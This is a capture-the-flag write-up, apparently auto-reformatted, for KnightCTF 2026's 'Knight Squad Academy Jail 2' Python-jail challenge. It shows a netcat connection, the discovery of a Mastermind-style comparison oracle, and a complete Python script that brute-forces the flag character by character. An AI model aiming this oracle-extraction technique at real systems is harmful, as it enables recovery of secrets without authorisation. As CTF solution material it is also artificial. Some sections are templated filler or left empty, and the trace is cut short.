# Knight Squad Academy Jail 2 - PWN Challenge Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-38E9D6FD35D74C15`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: KnightCTF 2026/writeups/PWN_Jail2.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/PWN_Jail2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** KnightCTF 2026
**Difficulty:** 

## Description

CTF: KnightCTF 2026 Challenge: Knight Squad Academy Jail 2 Category: PWN / Jail

## Concept

CTF: KnightCTF 2026 Challenge: Knight Squad Academy Jail 2 Category: PWN / Jail

## Objective

Reproduce the documented solution for Knight Squad Academy Jail 2 - PWN Challenge Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Connecting to the Service
- Discovering the Oracle
- Mastermind-Style Response
- Testing the Theory

## Tools

netcat, python

## Phases

### analysis: Connecting to the Service

We're dropped into a Python jail with heavy restrictions. Most inputs are rejected with generic errors, indicating a strict parser with a blacklist.

```bash
nc {target_ip} 41567
```

### recon: Discovering the Oracle

The hint mentions a knight() function. Testing reveals: Key Finding: The flag length is exactly 30 characters.

```python
>>> knight("A")
too short

>>> knight("A"*29)
too short

>>> knight("A"*30)
1 0

>>> knight("A"*31)
too long
```

**Expected:** reveals: Key Finding: The flag length is exactly 30 characters.

### analysis: Mastermind-Style Response

For a length-30 guess, the response format is: Where: first = Number of correct characters in the correct position second = Number of correct characters in the wrong position

Documented artifact:

### analysis: Testing the Theory

This confirms a Mastermind-style oracle!

```python
>>> knight("A"*30)
1 0   # One 'A' in correct position

>>> knight("B"*30)
0 0   # No 'B' in the flag

>>> knight("K"*30)
1 0   # One 'K' in correct position (likely position 0)
```

### analysis: Step 1: Find a Filler Character

We need a character that does NOT appear in the flag (returns 0 0):

```python
>>> knight("X"*30)
0 0   # Perfect! 'X' is our filler
```

### analysis: Python Implementation

Perform the documented Python Implementation step.

```python
#!/usr/bin/env python3
import socket
import re
import string

HOST = '{target_ip}'
PORT = 41567
FLAG_LEN = 30

class JailConnection:
    def __init__(self):
        self.sock = None
    
    def connect(self):
        self.sock = socket.socket()
        self.sock.settimeout(10)
        self.sock.connect((HOST, PORT))
        # Consume banner
        self.sock.recv(4096)
    
    def knight(self, guess):
        cmd = f'knight("{guess}")\n'
        self.sock.send(cmd.encode())
        
        self.sock.settimeout(2)
        r = ""
        for _ in range(3):
            try:
                chunk = self.sock.recv(4096).decode()
                r += chunk
                if '>' in chunk:
                    break
            except:
                break
        
        match = re.search(r'(\d+)\s+(\d+)', r)
        if match:
            return int(match.group(1)), int(match.group(2))
        return None, None

def solve():
    conn = JailConnection()
    conn.connect()
    
    # Find filler character
    filler = 'X'
    
    # Charset - prioritize likely flag characters
    charset = "<REDACTED_FLAG>" + string.ascii_letters + string.digits + "!-"
    
    flag = [filler] * FLAG_LEN
    
    for pos in range(FLAG_LEN):
        baseline, _ = conn.knight(''.join(flag))
        
        for c in charset:
            if c == filler:
                continue
            
            test = list(flag)
            test[pos] = c
            
            score, _ = conn.knight(''.join(test))
            
            if score and score > baseline:
                flag[pos] = c
                print(f"[Pos {pos:2d}] '{c}' -> {''.join(flag)}")
                break
    
    return ''.join(flag)

if __name__ == "__main__":
    print(solve())
```

### analysis: Execution Trace

Running the solver shows the flag being recovered character by character:

**Expected:** [*] Brute forcing 30 positions...

[Pos  0] 'K' -> K?????????????????????????????
[Pos  1] 'C' -> KC????????????????????????????
[Pos  2] 'T' -> KCT???????????????????????????
[Pos  3] 'F' -> KCTF??????????????????????????
[Pos  4] '{' -> <REDACTED_FLAG>
[Pos  5] '_' -> <REDACTED_FLAG>
[Pos  6] 'a' -> <REDACTED_FLAG>
[Pos  7] 'N' -> <REDACTED_FLAG>
[Pos  8] 'O' -> <REDACTED_FLAG>
[Pos  9] 't' -> <REDACTED_FLAG>
[Pos 10] 'H' -> <REDACTED_FLAG>
[Pos 11] 'E' -> <REDACTED_FLAG>
[Pos 12] 'R' -> <REDACTED_FLAG>
[Pos 13] '_' -> <REDACTED_FLAG>
[Pos 14] 'J' -> <REDACTED_FLAG>
[Pos 15] 'A' -> <REDACTED_FLAG>
[Pos 16] 'I' -> <REDACTED_FLAG>
[Pos 17] 'L' -> <REDACTED_FLAG>
[Pos 18] '_' -> <REDACTED_FLAG>
[Pos 19] 'Y' -> <REDACTED_FLAG>
[Pos 20] '0' -> <REDACTED_FLAG>

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:
<REDACTED_FLAG>

## Lessons Learned

- Oracle Attacks: Even minimal information leakage can compromise secrets 2.
- Mastermind Logic: Classic game theory applies to security challenges 3.
- Incremental Recovery: Build the solution one character at a time 4.
- Connection Resilience: Handle network issues gracefully in exploit code

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `KnightCTF 2026/writeups/PWN_Jail2.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/PWN_Jail2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
